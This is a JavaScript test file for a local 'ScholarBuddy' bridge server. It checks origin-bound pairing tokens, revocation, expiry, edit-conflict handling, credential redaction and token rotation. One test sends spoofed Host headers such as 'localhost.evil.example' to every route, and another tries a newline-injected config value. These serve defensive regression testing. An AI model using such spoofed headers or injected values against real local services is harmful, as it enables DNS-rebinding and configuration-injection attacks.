    assert.ok(!(await readFile(file, "utf8")).includes(token));
    const reopened = await openGrantStore(file);
    assert.equal(reopened.verify(allowedOrigin, token)?.origin, allowedOrigin);
    // A list that cannot be read trusts nobody rather than everybody.
    await writeFile(file, "{not json");
    assert.equal((await openGrantStore(file)).verify(allowedOrigin, token), null);
    for (const invalid of ["", "short", " ".repeat(40)])
      assert.equal(
        authorize(
          new Request("http://127.0.0.1/health", {
            headers: { Origin: allowedOrigin, Authorization: `Bearer ${invalid}` },
          }),
          { ...config(directory), _bridgeToken: invalid },
        ).status,
        401,
      );
  } finally {
    await rm(directory, { recursive: true, force: true });
  }
});

function perSite(vault, store) {
  return {
    ...config(vault),
    SCHOLARBUDDY_ORIGINS: `${allowedOrigin},https://backup.example`,
    _bridgeToken: undefined,
    _grants: store,
  };
}
const bridgeCall = (settings, origin, token, pathname = "/health", init = {}) =>
  handle(
    new Request(`http://127.0.0.1:32145${pathname}`, {
      ...init,
      headers: {
        Origin: origin,
        ...(token ? { Authorization: `Bearer ${token}` } : {}),
        ...(init.headers || {}),
      },
    }),
    settings,
  );
const jsonBody = (method, body) => ({
  method,
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify(body),
});
async function setupSession(settings) {
  const page = await handle(new Request("http://127.0.0.1:32145/setup"), settings);
  const session = (await page.text()).match(/"session":"([A-Za-z0-9_-]+)"/)[1];
  return (pathname, init = {}) =>
    handle(
      new Request(`http://127.0.0.1:32145${pathname}`, {
        ...init,
        headers: { "X-ScholarBuddy-Setup": session, ...(init.headers || {}) },
      }),
      settings,
    );
}

test("each site pairs for its own credential, which no other origin can use", async () => {
  const directory = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-grants-"));
  try {
    const store = createGrantStore(path.join(directory, "grants.json"));
    await store.load();
    const settings = perSite(directory, store);
    const page = await handle(new Request("http://127.0.0.1:32145/pair"), settings);
    const code = (await page.text()).match(/<code id="token">([^<]+)</)[1];
    const first = await bridgeCall(
      settings,
      allowedOrigin,
      "",
      "/pair/exchange",
      jsonBody("POST", { code }),
    );
    assert.equal(first.status, 200);
    const { token } = await first.json();
    assert.equal((await bridgeCall(settings, allowedOrigin, token)).status, 200);
    // The same credential presented from another allowed site is just a stranger.
    const elsewhere = await bridgeCall(settings, "https://backup.example", token);
    assert.equal(elsewhere.status, 401);
    assert.equal((await elsewhere.json()).code, "pairing_required");
    assert.deepEqual(
      store.list().map((grant) => [grant.origin, grant.access]),
      [[allowedOrigin, "full"]],
    );

    // A code minted for the setup page's return trip only works where it was sent.
    const setup = await setupSession(settings);
    const returnTrip = async () =>
      new URL(
        (
          await (
            await setup("/setup/pair", jsonBody("POST", { returnOrigin: "https://backup.example" }))
          ).json()
        ).url,
      );
    const stolen = new URLSearchParams((await returnTrip()).hash.slice(1)).get("bridge-pair");
    assert.equal(
      (
        await bridgeCall(
          settings,
          allowedOrigin,
          "",
          "/pair/exchange",
          jsonBody("POST", { code: stolen }),
        )
      ).status,
      401,
    );
    const destination = await returnTrip();
    assert.equal(destination.origin, "https://backup.example");
    const second = await bridgeCall(
      settings,
      "https://backup.example",
      "",
      "/pair/exchange",
      jsonBody("POST", { code: new URLSearchParams(destination.hash.slice(1)).get("bridge-pair") }),
    );
    assert.equal(second.status, 200);
    assert.notEqual((await second.json()).token, token);
  } finally {
    await rm(directory, { recursive: true, force: true });
  }
});

test("a paired site can be limited to reading, revoked from setup, and can disconnect itself", async () => {
  const directory = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-grants-"));
  try {
    const store = createGrantStore(path.join(directory, "grants.json"));
    await store.load();
    const settings = perSite(directory, store);
    const token = await store.issue(allowedOrigin);
    const backup = await store.issue("https://backup.example");
    const save = () =>
      bridgeCall(
        settings,
        allowedOrigin,
        token,
        "/workbench/record",
        jsonBody("POST", { collection: "ideas", record: { title: "An idea" } }),
      );
    assert.equal((await save()).status, 201);

    // The list is for the person at this Mac, not for a paired site.
    assert.equal(
      (await handle(new Request("http://127.0.0.1:32145/setup/grants"), settings)).status,
      401,
    );
    const setup = await setupSession(settings);
    const listed = await (await setup("/setup/grants")).json();
    assert.equal(listed.perSite, true);
    assert.equal(listed.grants.length, 2);
    assert.ok(!JSON.stringify(listed).includes(token));
    const id = (origin) => listed.grants.find((grant) => grant.origin === origin).id;

    await setup("/setup/grants", jsonBody("POST", { id: id(allowedOrigin), access: "read" }));
    const refused = await save();
    assert.equal(refused.status, 403);
    assert.equal((await refused.json()).code, "read_only");
    assert.equal(
      (await bridgeCall(settings, allowedOrigin, token, "/workbench/state")).status,
      200,
    );
    assert.equal(
      (
        await bridgeCall(
          settings,
          allowedOrigin,
          token,
          "/calendar/event",
          jsonBody("DELETE", { id: "evt" }),
        )
      ).status,
      403,
    );

    // Pairing again does not lift the limit, and the browser's old credential is
    // traded in rather than left alive beside the new one.
    const page = await handle(new Request("http://127.0.0.1:32145/pair"), settings);
    const code = (await page.text()).match(/<code id="token">([^<]+)</)[1];
    const again = await bridgeCall(
      settings,
      allowedOrigin,
      token,
      "/pair/exchange",
      jsonBody("POST", { code }),
    );
    const renewed = (await again.json()).token;
    assert.notEqual(renewed, token);
    assert.equal(store.verify(allowedOrigin, token), null);
    assert.equal(store.verify(allowedOrigin, renewed)?.access, "read");
    assert.equal(store.list().filter((grant) => grant.origin === allowedOrigin).length, 1);
    await setup(
      "/setup/grants",
      jsonBody("POST", { id: store.verify(allowedOrigin, renewed).id, access: "read" }),
    );

    // Read-only still lets the site give its credential back.
    const revoked = await bridgeCall(settings, allowedOrigin, renewed, "/pair/revoke", {
      method: "POST",
    });
    assert.deepEqual(await revoked.json(), { revoked: true });
    assert.equal((await bridgeCall(settings, allowedOrigin, renewed)).status, 401);

    assert.equal((await bridgeCall(settings, "https://backup.example", backup)).status, 200);
    await setup("/setup/grants", jsonBody("DELETE", { id: id("https://backup.example") }));
    assert.equal((await bridgeCall(settings, "https://backup.example", backup)).status, 401);
    await assert.rejects(
      setup("/setup/grants", jsonBody("DELETE", { id: "missing" })),
      (error) => error.status === 404,
    );
  } finally {
    await rm(directory, { recursive: true, force: true });
  }
});

test("paired access lapses when it goes unused or simply gets old", async () => {
  const directory = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-grants-"));
  const DAY = 86_400_000;
  try {
    let now = Date.UTC(2026, 0, 1);
    const file = path.join(directory, "grants.json");
    const store = createGrantStore(file, { clock: () => now });
    await store.load();

    const idle = await store.issue(allowedOrigin);
    now += GRANT_IDLE_MS - DAY;
    assert.ok(store.verify(allowedOrigin, idle), "used within the idle window");
    now += GRANT_IDLE_MS + DAY;
    assert.equal(store.verify(allowedOrigin, idle), null, "left unused past the idle window");

    const busy = await store.issue(allowedOrigin);
    const issued = now;
    while (now + 7 * DAY < issued + GRANT_MAX_AGE_MS) {
      now += 7 * DAY;
      assert.ok(store.verify(allowedOrigin, busy), "in weekly use");
    }
    now = issued + GRANT_MAX_AGE_MS + 1;
    assert.equal(store.verify(allowedOrigin, busy), null, "too old however often it is used");

    await store.flush();
  } finally {
    await rm(directory, { recursive: true, force: true });
  }
});

test("external Obsidian edits conflict with stale saves and deletes even at the same version", async () => {
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-external-edit-"));
  try {
    const first = await saveRecord(config(vault), "ideas", {
      title: "Idea",
      description: "Original",
    });
    const file = path.join(vault, "ScholarBuddy", "ideas", `${first.id}.md`);
    const original = await readFile(file, "utf8");
    assert.doesNotMatch(original, /contentHash:/);
    const edited = original.replace("Original", "Edited in Obsidian");
    await writeFile(file, edited);
    await assert.rejects(
      saveRecord(config(vault), "ideas", { ...first, title: "Stale" }),
      (error) => error.code === "content_conflict",
    );
    await assert.rejects(
      deleteRecord(config(vault), "ideas", first.id, first.version, first.contentHash),
      (error) => error.code === "content_conflict",
    );
    assert.equal(await readFile(file, "utf8"), edited);
    const state = await (await handle(request("/workbench/state"), config(vault))).json();
    assert.equal(state.ideas[0].version, first.version);
    assert.notEqual(state.ideas[0].contentHash, first.contentHash);
    const { contentHash: omitted, ...withoutHash } = state.ideas[0];
    assert.ok(omitted);
    await assert.rejects(
      saveRecord(config(vault), "ideas", withoutHash),
      (error) => error.code === "content_hash_required",
    );
    const saved = await saveRecord(config(vault), "ideas", { ...state.ideas[0], title: "Fresh" });
    assert.equal(saved.description, "Edited in Obsidian");
    assert.notEqual(saved.contentHash, state.ideas[0].contentHash);
    await deleteRecord(config(vault), "ideas", saved.id, saved.version, saved.contentHash);
    await assert.rejects(
      saveRecord(config(vault), "ideas", saved),
      (error) => error.code === "content_conflict",
    );
  } finally {
    await rm(vault, { recursive: true, force: true });
  }
});

test("concurrent configuration updates preserve every field and recover after validation failure", async () => {
  const directory = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-config-race-"));
  const file = path.join(directory, "settings");
  try {
    await writeFile(file, "# Keep comment\nEXISTING=yes\n");
    await Promise.all(
      Array.from({ length: 12 }, (_, index) =>
        updateLocalConfig(file, { [`SETTING_${index}`]: String(index) }),
      ),
    );
    const parsed = parseEnv(await readFile(file, "utf8"));
    assert.equal(parsed.EXISTING, "yes");
    for (let index = 0; index < 12; index += 1)
      assert.equal(parsed[`SETTING_${index}`], String(index));
    const results = await Promise.allSettled([
      updateLocalConfig(file, { BAD: "line\nbreak" }),
      updateLocalConfig(file, { RECOVERED: "yes" }),
    ]);
    assert.equal(results[0].status, "rejected");
    assert.equal(results[1].status, "fulfilled");
    assert.equal(parseEnv(await readFile(file, "utf8")).RECOVERED, "yes");
    assert.deepEqual(await readdir(directory), ["settings"]);
    assert.equal((await stat(file)).mode & 0o777, 0o600);
  } finally {
    await rm(directory, { recursive: true, force: true });
  }
});

test("submission retries complete a partial commit without duplicate events or revision rounds", async () => {
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-submission-recovery-"));
  try {
    await saveRecord(config(vault), "submission-attempts", {
      id: "SUB-retry",
      title: "Paper",
      status: "Revision Required",
      round: "Initial",
      stageStartedAt: "2026-08-01T00:00:00.000Z",
    });
    const history = path.join(vault, "ScholarBuddy", ".history");
    await mkdir(history);
    const blocker = path.join(history, "submission-attempts");
    await writeFile(blocker, "Simulate failure of the second write");
    const incoming = {
      attemptId: "SUB-retry",
      status: "Revised Submission",
      eventDate: "2026-08-02T00:00:00.000Z",
    };
    await assert.rejects(
      addSubmissionEvent(config(vault), incoming),
      (error) => error.code === "ENOTDIR",
    );
    const state = async () => (await handle(request("/workbench/state"), config(vault))).json();
    const partial = await state();
    assert.equal(partial["submission-events"].length, 1);
    assert.equal(partial["submission-attempts"][0].status, "Revision Required");
    await rm(blocker);
    await addSubmissionEvent(config(vault), incoming);
    await addSubmissionEvent(config(vault), incoming);
    const recovered = await state();
    assert.equal(recovered["submission-events"].length, 1);
    assert.equal(recovered["submission-attempts"][0].status, "Revised Submission");
    assert.equal(recovered["submission-attempts"][0].round, "R1");
    assert.equal((await syncSubmissionEmails(config(vault), [])).updated.length, 0);
  } finally {
    await rm(vault, { recursive: true, force: true });
  }
});

test("email sync recovers its persisted event after a failed attempt write", async () => {
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-mail-recovery-"));
  try {
    await saveRecord(config(vault), "submission-attempts", {
      id: "SUB-mail",
      title: "Paper",
      submissionId: "J-101",
      status: "Submitted",
      stageStartedAt: "2026-08-01T00:00:00.000Z",
    });
    const history = path.join(vault, "ScholarBuddy", ".history");
    await mkdir(history);
    const blocker = path.join(history, "submission-attempts");
    await writeFile(blocker, "Fail attempt write");
    const emails = [
      {
        id: "mail-retry",
        subject: "J-101 is now under review",
        receivedAt: "2026-08-02T00:00:00.000Z",
      },
    ];
    await assert.rejects(
      syncSubmissionEmails(config(vault), emails),
      (error) => error.code === "ENOTDIR",
    );
    await rm(blocker);
    // No in-memory retry state or original mail is needed.
    assert.equal((await syncSubmissionEmails({ ...config(vault) }, [])).updated.length, 1);
    assert.equal((await syncSubmissionEmails(config(vault), emails)).updated.length, 0);
    const state = await (await handle(request("/workbench/state"), config(vault))).json();
    assert.equal(state["submission-events"].length, 1);
    assert.equal(state["submission-attempts"][0].status, "Under Review");
  } finally {
    await rm(vault, { recursive: true, force: true });
  }
});

test("submission recovery leaves later edits and same-day stage changes intact", async () => {
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-replay-order-"));
  try {
    await saveRecord(config(vault), "submission-attempts", {
      id: "SUB-order",
      title: "Paper",
      status: "Submitted",
      round: "Initial",
      stageStartedAt: "2026-08-01T00:00:00.000Z",
    });
    for (const status of [
      "Revision Required",
      "Revised Submission",
      "Under Review",
      "Revision Required",
      "Revised Submission",
    ])
      await addSubmissionEvent(config(vault), {
        attemptId: "SUB-order",
        status,
        eventDate: "2026-08-02",
      });
    assert.equal((await syncSubmissionEmails(config(vault), [])).updated.length, 0);
    const state = await (await handle(request("/workbench/state"), config(vault))).json();
    assert.equal(state["submission-attempts"][0].round, "R2");
    assert.equal(state["submission-attempts"][0].status, "Revised Submission");
    assert.equal(state["submission-events"].length, 5);
    const edited = await saveRecord(config(vault), "submission-attempts", {
      ...state["submission-attempts"][0],
      status: "Accepted",
    });
    await syncSubmissionEmails(config(vault), []);
    const after = await (await handle(request("/workbench/state"), config(vault))).json();
    assert.deepEqual(after["submission-attempts"][0], edited);
  } finally {
    await rm(vault, { recursive: true, force: true });
  }
});

test("HTTP transport rejects hostile Host headers before all routes", async () => {
  const server = createBridgeServer(Promise.resolve(config("/tmp/unused")));
  await new Promise((resolve) => server.listen(0, "127.0.0.1", resolve));
  const port = server.address().port;
  const send = (host, pathname, method = "GET") =>
    new Promise((resolve, reject) => {
      const req = httpRequest(
        {
          hostname: "127.0.0.1",
          port,
          path: pathname,
          method,
          setHost: false,
          headers: host === null ? {} : { Host: host },
        },
        (res) => {
          let body = "";
          res.setEncoding("utf8");
          res.on("data", (chunk) => {
            body += chunk;
          });
          res.on("end", () => resolve({ status: res.statusCode, body }));
        },
      );
      req.on("error", reject);
      req.end();
    });
  try {
    for (const host of [
      "evil.example",
      "localhost.evil.example",
      "127.0.0.1.evil.example",
      "localhost:99999",
      "localhost:0",
      "localhost@evil.example",
    ]) {
      for (const route of ["/setup", "/pair", "/health", "/pair/exchange"]) {
        const response = await send(host, route);
        assert.equal(response.status, 400);
        assert.equal(JSON.parse(response.body).code, "host_denied");
      }
      assert.equal((await send(host, "/setup/provider", "POST")).status, 400);
      assert.equal((await send(host, "/health", "OPTIONS")).status, 400);
    }
    assert.equal((await send(null, "/setup")).status, 400);
    for (const host of [`localhost:${port}`, `127.0.0.1:${port}`, `LOCALHOST:${port}`]) {
      assert.equal((await send(host, "/setup")).status, 200);
      assert.equal((await send(host, "/pair")).status, 200);
      assert.equal((await send(host, "/health")).status, 403);
    }
  } finally {
    await new Promise((resolve) => server.close(resolve));
  }
});

test("provider diagnostics redact exact opaque credentials in messages and codes", async (t) => {
  let key = "";
  let logs = "";
  const status = { value: 400 };
  t.mock.method(process.stderr, "write", (chunk) => {
    logs += String(chunk);
    return true;
  });
  const provider = createServer((incoming, outgoing) => {
    outgoing.writeHead(status.value, { "Content-Type": "application/json" });
    outgoing.end(
      JSON.stringify({ error: { code: `bad_${key}`, message: `PRIVATE-PROMPT ${key} ${key}` } }),
    );
  });
  await new Promise((resolve) => provider.listen(0, "127.0.0.1", resolve));
  try {
    for (const credential of [
      "AIzaFakeCredentialForRegression123456",
      "opaque_token_no_known_prefix",
      "literal.+[credential]$12345",
    ]) {
      key = credential;
      for (const httpStatus of [400, 401, 403, 429, 500]) {
        status.value = httpStatus;
        logs = "";
        await assert.rejects(
          testProviderModel(
            { DEEPSEEK_BASE_URL: `http://127.0.0.1:${provider.address().port}` },
            { provider: "deepseek", apiKey: key, model: "test" },
          ),
          (error) => {
            assert.equal(error.status, 502);
            assert.ok(!error.message.includes(key));
            assert.ok(!error.publicMessage.includes(key));
            assert.doesNotMatch(error.message, /PRIVATE-PROMPT|bad_/);
            return true;
          },
        );
        assert.ok(!logs.includes(key));
        assert.match(logs, /\[redacted\]/);
      }
    }
  } finally {
    await new Promise((resolve) => provider.close(resolve));
    t.mock.restoreAll();
  }
});

test("token rotation refuses a fixed token and otherwise revokes every paired browser", async () => {
  const directory = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-rotation-"));
  const file = path.join(directory, "grants.json");
  try {
    const store = createGrantStore(file);
    await store.load();
    const token = await store.issue(allowedOrigin);
    for (const override of ["", "fixed-credential-that-must-not-be-logged"]) {
      await assert.rejects(
        rotateBridgeToken({ SCHOLARBUDDY_BRIDGE_TOKEN: override }, file),
        (error) => {
          assert.match(error.message, /SCHOLARBUDDY_BRIDGE_TOKEN overrides/);
          if (override) assert.ok(!error.message.includes(override));
          return true;
        },
      );
      const kept = createGrantStore(file);
      await kept.load();
      assert.ok(kept.verify(allowedOrigin, token), "a refused rotation revokes nobody");
    }
    await rotateBridgeToken({}, file);
    // A Bridge that was running through the rotation still holds the old list in
    // memory. Its next write must not put the revoked browsers back. (A pairing in
    // the very millisecond of the revocation is revoked with the rest.)
    await new Promise((resolve) => setTimeout(resolve, 5));
    const later = await store.issue("https://backup.example");
    assert.equal(store.verify(allowedOrigin, token), null);
    assert.ok(store.verify("https://backup.example", later));
    await rotateBridgeToken({}, file);
    const after = createGrantStore(file);
    await after.load();
    assert.equal(after.verify(allowedOrigin, token), null);
    assert.deepEqual(after.list(), []);
    assert.equal((await stat(file)).mode & 0o777, 0o600);
  } finally {
    await rm(directory, { recursive: true, force: true });
  }
});

test("rotation CLI detects overrides from both env file and process environment", async () => {
  const directory = await realpath(
    await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-rotation-cli-")),
  );
  try {
    for (const folder of ["bridge", "shared"]) {
      await mkdir(path.join(directory, folder));
      const source = new URL(`../${folder}/`, import.meta.url);
      for (const name of (await readdir(source)).filter((name) => name.endsWith(".mjs")))
        await writeFile(path.join(directory, folder, name), await readFile(new URL(name, source)));
    }
    const file = path.join(directory, "bridge", ".scholarbuddy-grants.json");
    const store = createGrantStore(file);
    await store.load();
    await store.issue(allowedOrigin);
    const paired = await readFile(file, "utf8");
    for (const fromFile of [true, false]) {
      const secret = "override-value-must-not-appear-in-output";
      await writeFile(
        path.join(directory, ".env.local"),
        fromFile ? `SCHOLARBUDDY_BRIDGE_TOKEN=${secret}\n` : "",
      );
      const env = { ...process.env };
      delete env.SCHOLARBUDDY_BRIDGE_TOKEN;
      if (!fromFile) env.SCHOLARBUDDY_BRIDGE_TOKEN = secret;
      await assert.rejects(
        promisify(execFile)(
          process.execPath,
          [path.join(directory, "bridge", "server.mjs"), "--rotate-token"],
          { env },
        ),
        (error) => {
          assert.match(error.stderr, /SCHOLARBUDDY_BRIDGE_TOKEN overrides/);
          assert.ok(!error.stderr.includes(secret));
          assert.doesNotMatch(error.stdout, /token rotated/i);
          return true;
        },
      );
      assert.equal(await readFile(file, "utf8"), paired);
    }
  } finally {
    await rm(directory, { recursive: true, force: true });
  }
});
